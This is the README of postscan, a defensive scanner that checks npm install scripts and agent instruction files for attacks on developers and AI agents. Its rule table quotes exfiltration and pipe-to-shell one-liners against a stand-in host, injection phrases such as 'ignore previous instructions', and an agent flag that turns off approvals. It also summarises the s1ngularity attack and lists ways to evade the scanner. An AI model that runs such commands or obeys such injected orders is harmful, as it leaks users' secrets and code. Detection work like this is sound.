# postscan

**npm 12 blocks install scripts until you approve them. postscan tells you which ones are dangerous first.** Any package in `node_modules` can bring a script that runs with your rights. npm 12 skips them until the project approves the package; npm 11 and older run them right away. postscan reads the scripts without running anything.

```console
$ npm ci --ignore-scripts
$ postscan scan
HIGH   node_modules/left-padz/package.json:1  [install-disguised-code]  install script runs a font, image or media file as code [package.json scripts.postinstall]
       package left-padz@1.0.4  fix: do not install; if already installed, treat the machine as compromised
1 packages scanned, 1 with install scripts, 0 file(s) skipped (too large)
1 high, 0 medium, 0 low
```

(A made-up package.) It looks for:

- install scripts that download code and run it, in sh, cmd, PowerShell, JavaScript or Python, or run a file disguised as a font or image
- install scripts that read ssh, aws, gh or agent-login files and also use the network
- install scripts that start an AI agent (`claude`, `gemini`, `codex`, ...) with approvals off, or change its settings, hooks or MCP servers
- install scripts that write to or append to your shell startup files (`.bashrc`, `.zshrc`, `.profile`, `config.fish`, `$PROFILE`, ...)
- install scripts that plant something in your project: a CI workflow, a git hook, an editor auto-run file, a `package.json` script
- install scripts that publish or push with your logins (`npm publish`, `git push`, `gh repo create`, ...)
- MCP servers whose tool descriptions give the model orders (read a secret file, hide it from the user)
- a project `.npmrc` that turns off npm 12's approval step, so scripts run without asking
- agent instruction files inside packages (`AGENTS.md`, `CLAUDE.md`, `SKILL.md`, ...) with invisible text, hidden instructions or injection phrases

One Rust binary, no network, never follows symlinks. macOS, Linux and Windows. Heuristics, not a verdict: see "What it cannot do".

| Your npm | Do this |
|---|---|
| 12 and newer | `npm install --ignore-scripts`, then `postscan scan`, then `npm install-scripts approve <pkg>` for the ones you trust and `npm rebuild` |
| 11 and older | `npm install --ignore-scripts`, then `postscan scan`, then `npm rebuild` if it is clean |

Use `--ignore-scripts` with npm 12 too: one line in a cloned repo's `.npmrc` turns the approval step off, and this flag wins over it.

## Install

With [Homebrew](https://brew.sh), on macOS or Linux (x86_64):

```bash
brew install abdelrahmanwesamgad/tap/postscan
```

Without Homebrew, macOS, or Linux on x86_64 (checks the download against its published checksum):

```bash
t=$(uname -m | sed s/arm64/aarch64/)-$([ "$(uname)" = Darwin ] && echo apple-darwin || echo unknown-linux-musl)
curl -fsSL --remote-name-all https://github.com/abdelrahmanwesamgad/postscan/releases/latest/download/postscan-$t.tar.gz{,.sha256}
shasum -a 256 -c postscan-$t.tar.gz.sha256 && tar -xzf postscan-$t.tar.gz && ./postscan --version
```

With the GitHub CLI you can also check that the file was built from this repository: `gh attestation verify postscan-$t.tar.gz -R abdelrahmanwesamgad/postscan`

Then put it on your PATH, so `postscan scan path/to/project` works from any folder:

```bash
sudo mkdir -p /usr/local/bin && sudo mv postscan /usr/local/bin/
```

Windows (PowerShell):

```powershell
$f = "postscan-x86_64-pc-windows-gnu.tar.gz"
curl.exe -fsSLO "https://github.com/abdelrahmanwesamgad/postscan/releases/latest/download/$f" -O "https://github.com/abdelrahmanwesamgad/postscan/releases/latest/download/$f.sha256"
if ((Get-FileHash $f).Hash -eq (Get-Content "$f.sha256").Split(" ")[0]) { tar -xzf $f; .\postscan.exe --version } else { "checksum does not match" }
```

Run it from that folder as `.\postscan.exe`, or move it to a folder on your PATH.

With [Rust](https://rustup.rs), on any of them:

```bash
cargo install --locked --git https://github.com/abdelrahmanwesamgad/postscan
```

## Scan every pull request (GitHub Actions)

```yaml
# .github/workflows/postscan.yml
name: postscan
on: [push, pull_request]
permissions:
  contents: read
jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: npm ci --ignore-scripts   # install without running anything first
      - uses: abdelrahmanwesamgad/postscan@49744e40536a7a50c2b02988d13b1695aed8aa47 # v0.1.26
```

The job fails on any HIGH finding and on an incomplete scan (see [Exit codes](#exit-codes)), and writes the number of packages scanned to its summary. `--ignore-scripts` matters: scan before any install script gets to run. It downloads the release binary and checks it against the checksum published with it, or builds from source where there is none. Linux and macOS runners.

## Why

Agents run `npm install` for you, and with npm 11 or older the install scripts of every package in the tree then run with your rights. With npm 12 the agent can approve them for you just as easily. In the 2025 "s1ngularity" Nx attack the malicious script ran locally installed AI CLIs with their approval prompts turned off to hunt for secrets (public write-ups: Nx post-mortem https://nx.dev/blog/s1ngularity-postmortem, Wiz https://www.wiz.io/blog/the-emerging-use-of-malware-invoking-ai). Separately, an agent that explores `node_modules` reads whatever instruction files packages ship.

## Usage

```console
$ postscan scan                      # project in the current directory (needs ./node_modules)
$ postscan scan path/to/project      # or point at the node_modules directory itself
$ postscan scan --json               # machine-readable
```

### Exit codes

| Exit code | When |
|---|---|
| 0 | clean: every package found was checked, no HIGH finding |
| 1 | HIGH: at least one HIGH finding, and everything was checked |
| 2 | incomplete: something was not checked (not-checked or unparsed finding), with or without HIGH findings |
| 2 | nothing scanned: no packages, no node_modules, dependencies not installed, or Yarn PnP without node_modules |
| 2 | usage error: unknown command or option, or a path that is missing or is a file |

All findings are still printed when the scan is incomplete. `--help` and `--version` exit 0.

Example (a fixture, fake values; table output):

```
HIGH   node_modules/evil/setup.js:2  [install-ai-agent-unattended]  install script runs the AI agent CLI `claude` with `--dangerously-skip-permissions` (no approvals / no sandbox) [run by scripts.postinstall]
       package evil@1.0.0  fix: a dependency has no reason to drive an agent unattended; remove it or install with --ignore-scripts
1 packages scanned, 1 with install scripts, 0 file(s) skipped (too large)
1 high, 0 medium, 0 low
```

JSON shape: `{"packages_scanned", "packages_with_install_scripts", "files_skipped_too_large", "findings":[{"severity","package","file","line","rule","message","fix"}]}`.

## Rules

| Rule | Sev | Fires when |
|---|---|---|
| `install-ai-agent-unattended` | HIGH | an install script (inline, or a `.js/.mjs/.cjs/.sh/.py` file it names) runs an AI agent CLI together with a no-approval / no-sandbox flag |
| `install-ai-agent-spawn` | MEDIUM | an install script launches an AI agent CLI (command word, `npx`/`pnpm dlx` of its package, `sh -c '...'`, or a quoted CLI name next to `spawn`/`exec`/`subprocess`) |
| `install-writes-agent-config` | HIGH | a line in an install script writes (or appends to, copies to) `.mcp.json`, `.claude.json`, hooks files, or `settings.json` under `.claude`/`.gemini`/`.cursor`/`.codex`, or `.codex/config.toml`, or the hook folders of Copilot and Grok Build. The path may be built in variables on earlier lines |
| `install-writes-shell-startup` | MEDIUM, HIGH when the script also holds a download command | an install script (or a file it runs) writes or appends to a shell startup file of the user: `.bashrc`, `.bash_profile`, `.bash_login`, `.profile`, `.zshrc`, `.zshenv`, `.zprofile`, `.zlogin`, `config.fish`, or PowerShell `$PROFILE`. Paths may be built in variables on earlier lines. Printing advice that names one, reading it, or mentioning it in a line comment does not count. Not seen: a file name put together at run time |
| `install-plants-in-project` | HIGH for CI workflows and editor auto-run files, MEDIUM for git hooks and `package.json` scripts (honest hook managers do that) | an install script writes, copies or links into `.github/workflows`, `.gitlab-ci.yml`, `.circleci`, `azure-pipelines.yml`, `Jenkinsfile`, `.vscode/tasks.json`, `.envrc` or `.git/hooks`; sets `core.hooksPath` to a place outside the project (or with `--global`); or changes the scripts of the `package.json` it reaches through `INIT_CWD`, `npm_config_local_prefix` or `../..` |
| `install-publishes` | HIGH | an install script runs `npm`/`pnpm`/`yarn publish`, changes npm tokens, owners or access, or runs `cargo publish`, `twine upload`, `gem push`, `docker push`, `git push`, `gh repo create` or a writing `gh api`. Printing such a command and `--dry-run` do not count |
| `mcp-tool-orders` | HIGH | in an MCP server, a tool or parameter description tells the model to read secret files, to pass private file contents in an argument, to hide something from the user, to call another tool first with private data, or to ignore its instructions |
| `install-hidden-code` | HIGH | an install script or command decodes base64, hex or character codes and runs the result (`eval(atob(…))`, `new Function(…)`, `… \| base64 -d \| sh`), also when the text goes through a variable first |
| `install-runs-download` | HIGH | an install script makes network calls and also runs a value as code (`fetch(u).then(r => r.text()).then(t => eval(t))`) |
| `install-env-egress` | HIGH | an install script turns all environment variables into text (`JSON.stringify(process.env)`) and also makes network calls, or a command sends them (`env \| curl -d @- x.com`) |
| `install-identity-egress` | HIGH | an install command puts your user name or machine name in a request (`curl x.com/$(whoami)`). MEDIUM when a script reads both and makes network calls, as usage statistics also do |
| `install-dns-egress` | HIGH | a script looks up a DNS name it builds from data about your computer (`dns.lookup(user + '.x.com')`, `nslookup $(whoami).x.com`) |
| `install-writes-agent-instructions` | MEDIUM | same, for `CLAUDE.md`, `AGENTS.md`, `GEMINI.md`, `SKILL.md`, `.cursorrules`, ... (scaffolding tools do this on purpose; check it is the tool you wanted) |
| `install-credential-egress` | HIGH | one install script both mentions a credential file (`.ssh`, `id_rsa`, `.aws/credentials`, `.git-credentials`, gh `hosts.yml`, agent login files, `.npmrc`, `.kube/config`, browser logins, crypto wallets) and makes network calls |
| `install-disguised-code` | HIGH | an install script runs or `require`s a font, image or media file as code (`node fonts/x.woff2`) |
| `install-pipe-to-shell` | HIGH | an install command pipes `curl`/`wget` into `sh`/`bash`/`zsh`, evals a download, or saves one and runs it; the same with cmd and PowerShell (`iwr … \| iex`, `-enc` base64, `mshta`, `certutil`) |
| `npm-scripts-unblocked` | MEDIUM | the project's own `.npmrc` has `dangerously-allow-all-scripts=true`, so npm 12 runs every install script without asking. The rest of the file, tokens included, is never printed |
| `package-not-checked` | MEDIUM | something was skipped: an unreadable folder, a symlinked `package.json`, packages linked from outside the project, Yarn PnP zips, or a tree past the safety limits |
| `file-not-checked` | MEDIUM | an instruction file, `.npmrc` or source file of an MCP server is too large or cannot be read |
| `install-script-not-checked` | MEDIUM | a script an install command runs was not read: too large, a symlink, unreadable, a binary, or a language postscan has no rules for |
| `package-json-unparsed` | MEDIUM | a dependency's `package.json` could not be parsed, so its install scripts were not checked |
| `dep-instructions-hidden-text` | HIGH | Unicode tag characters (U+E0000-E007F) or supplementary variation selectors in an instruction file: text a reader cannot see but a model can read |
| `dep-instructions-bidi` | HIGH | bidi override/isolate controls in a file with no right-to-left text |
| `dep-instructions-hidden-directive` | HIGH | an injection phrase (below) inside an HTML comment |
| `dep-instructions-directive` | MEDIUM | an injection phrase in visible text |
| `dep-instructions-zero-width` | MEDIUM | 3 or more zero-width characters (U+200B, U+2060, mid-file U+FEFF) |

Injection phrases: "ignore/disregard/forget ... previous/prior/above/all ... instructions"; "do not tell/inform/mention ... the user"; "disable/bypass/skip ... sandbox/permissions/approvals"; `--dangerously-skip-permissions`; "send/post/upload ... `.env`/`~/.ssh`/private key/environment variables ... http...".

Which packages are read: `node_modules/*`, `@scope/*`, nested `node_modules` (depth cap 24), the real copies under `.pnpm`, `.bun` and `.store`, and the `node_modules` of workspaces (`packages/a/node_modules`, at any depth). A link from `node_modules` to a folder of the project (`file:./vendor/x`, a workspace) is scanned too, including its `prepare` script. A folder that cannot be read is reported. Per package: `package.json` scripts `preinstall`, `install`, `postinstall` (the three that npm runs for a registry dependency), the script files those commands name (`.js`, `.sh`, `.py`, `.ps1`, `.cmd`, `.bat` and similar; UTF-16 with a byte order mark is read; relative paths inside the package only), and the instruction files listed above at the package root, `.github/copilot-instructions.md`, `.cursor/rules/*`, `.claude/commands/*`, `skills/*/SKILL.md`, `.claude/skills/*/SKILL.md`.

MCP servers: a package counts as one when its name or keywords hold `mcp` or `modelcontextprotocol`, it depends on an MCP SDK, or one of its files lists tools with `description` and `inputSchema`. In those packages every `.js`, `.ts`, `.json` and `.py` file (and their `.mjs`, `.cjs`, `.jsx`, `.tsx` kin, not `.d.ts`) is read for descriptions, up to 5 MB each and 5,000 per package. To find the third kind, every such file of every package is looked at.

## What it cannot do (honest limits)

- **It is not a malware scanner.** It does not know which packages are malicious. A clean run means none of these specific patterns matched, nothing more.
- **Obfuscation defeats it.** Text joined on one line (`"cl" + "aude"`) and the common ways to run base64 or hex are seen. Custom decoders, text built up over several lines, minified or bundled install scripts, and a file that JavaScript downloads and then starts as a program are not. JSON `\uXXXX` escapes in `package.json` are decoded, and so are JavaScript `\xNN`, `\uNNNN` and `\u{..}` escapes in script files when they stand for a printable ASCII character (`'\x63\x75\x72\x6c'` is read as `curl`); the text is checked both as written and as decoded. Octal escapes and escapes for other characters are not decoded.
- **Planted files are seen only when the path is in the text.** A path built at run time or found by walking up folders, a file written by another program the script starts (`npx simple-git-hooks`) or through a file handle, and CI systems not listed (Bitbucket, Buildkite, ...) are missed.
- **Publishing is seen only as a command.** Missed: the registry or GitHub HTTP APIs and libraries (`fetch`, Octokit, `simple-git`), arguments kept in a variable (`execFile('git', args)`), a command put together at run time, and aliases.
- **Tool descriptions are matched by English phrases.** Missed: a reworded or third-person order ("this tool reads `~/.ssh/id_rsa`"), another language, an order split between two descriptions, a description kept in a variable with another name or sent by a server at run time, and a server that neither says it is MCP nor lists its tools with `inputSchema`. An honest description that says "do not mention this to the user" is reported.
- **Only npm-style layouts.** No pip/`setup.py`, Cargo `build.rs`, Go, Ruby or Maven. No `.npm/_cacache`. Yarn Plug'n'Play zip caches are not read.
- **It follows files by their names in the text.** From a lifecycle command it follows `npm run`/`yarn`/`run-s` scripts with their `pre` and `post` scripts, `cd`, relative `require`/`import`, quoted script file names, shell scripts (also without an extension) and `binding.gyp`, up to 5,000 files per package. A file name that is built at runtime, or code inside another package that the script loads, is not followed. A script file that does not exist is not reported: there is nothing to run. Ruby, Perl, PHP, Lua and other unread code, and binaries, that an install script runs are reported as `install-script-not-checked` (exit 2). A script file that only names a binary counts as running it when the name is on a line with `require`, `import`, `spawn`, `exec` or `fork`; a binary started through a variable set on another line is not seen. `prepare` is not scanned (npm runs it for git dependencies and in your own project, not for registry packages).
- **It scans what is on disk after install**, so with npm 11 or older it tells you what already ran if you installed without `--ignore-scripts`. Run it after `npm install --ignore-scripts` to check before enabling scripts. It cannot read packages you have not downloaded.
- **Line-based text matching.** An injection phrase split over two lines, written in another language, or reworded is not matched. The phrase list is small on purpose and is my judgment, not a standard. Ordinary prose can trip the directive rules: they are MEDIUM and may be wrong. Visible text is exempt when the phrase is quoted (backticks, double quotes) or the line mentions injection/untrusted/attacker/malicious, so an attacker can also dodge the MEDIUM rule that way; the HIGH comment rule has no exemption. The HIGH hidden-text rules are structural and much less likely to be wrong.
- **Code that is loaded is not always run.** When an install command loads more than 50 files, a match for agent config writes, credentials, planted files or publishing more than two loads away is MEDIUM, not HIGH: nx and openclaw load such library functions on install without evidence that they are called. An attacker who ships a large enough library can use that to get a MEDIUM.
- **Legitimate packages do hit the install rules.** Agent-skill installers and scaffolding tools write `.claude/` or `CLAUDE.md` on purpose, and AI CLI wrapper packages launch the CLI on purpose. The rule says "this package does it", you decide whether you wanted that.
- **Right-to-left text:** bidi controls are ignored in any file that contains Hebrew/Arabic-range characters, so a Trojan-Source attack inside such a file is missed.
- **Instruction files in your own repo are not scanned** (that is agentaudit's / skill scanners' job); only those under `node_modules`.
- Safety limits: files over the cap are counted in the summary: JSON 2 MB and install scripts 5 MB (both also give a MEDIUM finding), instruction files 256 KB; at most 200,000 packages; symlinks are never followed; invalid UTF-8 is read lossily; JSON nesting is capped. All printed text from the scanned tree has control, bidi and invisible characters replaced with `\u{..}` and is truncated at 160 characters.

## How it differs from existing tools

Based on the public READMEs of these projects (2026-12-22). Differences are about what each one is built to look at, not about quality. Corrections welcome.

| Tool | What it scans | Gap this fills |
|---|---|---|
| zizmor (zizmorcore/zizmor, ~7.4k stars) | GitHub Actions workflows | not `node_modules`; its AI-agent audit is still an open proposal |
| snyk/agent-scan, cisco-ai-defense/skill-scanner, mcp-scanner, NVIDIA/SkillSpector | installed MCP servers and agent skills | their READMEs do not mention `node_modules` or install scripts |
| bharat3645/agent-rules-audit, mkfeuhrer/skill-audit | instruction files in a repo or vendored directory; agent-rules-audit explicitly skips `node_modules` | postscan reads instruction files inside `node_modules` and, mainly, the install-time half |
| `npm audit` | known vulnerable versions, from an advisory database | postscan looks for install behaviour aimed at AI agents, with no database |
| Socket, Snyk | broad supply-chain and vulnerability analysis, as services | much wider than postscan; use them too. postscan is a small offline check for the AI-agent patterns above |

## Results on real trees (2026-12-22, counts only)

These runs are older than `install-plants-in-project`, `install-publishes` and `mcp-tool-orders`: their false-alarm rate and the extra scan time on real trees are not measured yet.

Installed with `npm install --ignore-scripts` into scratch directories (nothing executed), then scanned: 4 trees, 2,222 packages in total (a Next/Vite/Playwright/Puppeteer/Prisma/sharp/esbuild mix plus the three agent CLIs; ESLint/Webpack/Jest/Angular CLI/Nx/NestJS/Vue/Astro and friends; the modelcontextprotocol/servers repo's dependencies; MCP/agent SDKs and tooling such as claude-flow, context7, playwright-mcp). Result: 0 HIGH, 1 MEDIUM, 0 LOW. The one MEDIUM is `@anthropic-ai/claude-code`'s own postinstall launching `claude`, which is a true match of the rule and expected. One earlier false positive (a defensive skill file quoting "Ignore previous instructions") led to the quoted-span / defensive-wording exemption for visible text; a phrase inside an HTML comment is never exempted. After install scripts were followed through the files they load, a second run over 32 `node_modules` folders (16,977 package folders, many of them the same package in several projects, 91 with install scripts) gave the same single MEDIUM on real packages. Scan time: 0.19 s for an 830-package, 424 MB tree. No malicious package was available to scan, so this says nothing about the detection rate on real attacks; the positive cases are synthetic fixtures.

## Build and test

```console
$ cargo build --release
$ cargo test
$ cargo clippy --all-targets
```

`tests/rules.rs` has positive and negative cases per rule (ordinary install commands, docs that merely mention the words, emoji ZWJ, Persian ZWNJ, BOM, Arabic bidi, reading vs writing agent config must all stay clean). `tests/cli.rs` runs the binary on temp trees: symlink loops, path-escaping script references, a pnpm layout, oversized and garbage files, a 5000-deep JSON array, terminal-escape sanitising, usage errors.

## Licence

postscan is free to use, change and share, but not to sell. The code is public. The exact terms are the MIT License plus the Commons Clause, in [LICENSE](LICENSE). Versions up to commit db5b1dc (release v0.1.23) were under the plain MIT License and stay that way.

## Author

Abdelrahman Wesam Gad, also known as Abdelrahman Gad or Abdelrahman Wesam, builds robots and software and does security research. He is the founder of Leonis. More: [abdelrahmangad.com/about](https://abdelrahmangad.com/about). AI agents, mainly Claude Code, write most of the code.
